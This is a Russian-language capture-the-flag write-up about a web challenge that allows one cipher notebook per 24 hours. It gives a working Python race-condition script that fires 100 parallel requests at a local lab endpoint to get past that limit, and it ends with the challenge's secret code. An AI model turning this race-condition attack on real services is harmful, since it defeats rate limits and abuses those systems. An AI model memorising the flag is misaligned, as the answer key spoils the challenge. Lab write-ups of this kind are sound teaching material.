```
## Гонка за шифрами  
> Автор: Dsprtthg
```

## Описание
Система полагается на последовательность, но время — понятие растяжимое. Не так-ли? 

## Решение

Подключаемся к сервису:

```text
http://[HOST]:[PORT]
```
<img width="1055" height="831" alt="image" src="https://github.com/user-attachments/assets/545c38cd-f889-4f44-bc64-6e798db94e11" />


1. Регистрируемся и входим в учетную запись и переходим на страницу получения шифровальных блокнотов. Получаем первый и после попытки получения второго, видим, что шифровальный блокнот можно получить 1 раз в 24 часа.

2. Race condition.Создаем нового пользователя и пишем скрипт на отправку нескольких запросов параллельно.

```text
import requests
import concurrent.futures

def simple_exploit():
    s = requests.Session()
    
    username = "hacker_841274"
    password = "hacker_841274"
    
    print(f"[*] Registering as {username}")
    s.post('http://127.0.0.1:5000/register', 
           data={'username': username, 'password': password})
    
    s.post('http://127.0.0.1:5000/login', 
           data={'username': username, 'password': password})
    
    print("[*] Starting race condition attack...")
    
    def attack(i):
        try:
            r = s.post('http://127.0.0.1:5000/api/get_notebook')
            if r.status_code == 200 and r.json().get('success'):
                print(f"[{i}] Success!")
                return True
        except:
            pass
        return False
    
    with concurrent.futures.ThreadPoolExecutor(max_workers=50) as executor:
        results = list(executor.map(attack, range(100)))
    
    successes = sum(results)
    print(f"\n[*] Attack complete! Successes: {successes}")
    print(f"[*] Check http://127.0.0.1:5000/dashboard for flag")

if __name__ == "__main__":
    simple_exploit()
```


3. Необходимое количество блокнотов получено, сообщение расшифровано.

<img width="947" height="746" alt="image" src="https://github.com/user-attachments/assets/2ce1108f-2106-4db2-a7c2-afc7be5eaf05" />

## Секретный код


```text
NTY0NzM4MjkxMA
```




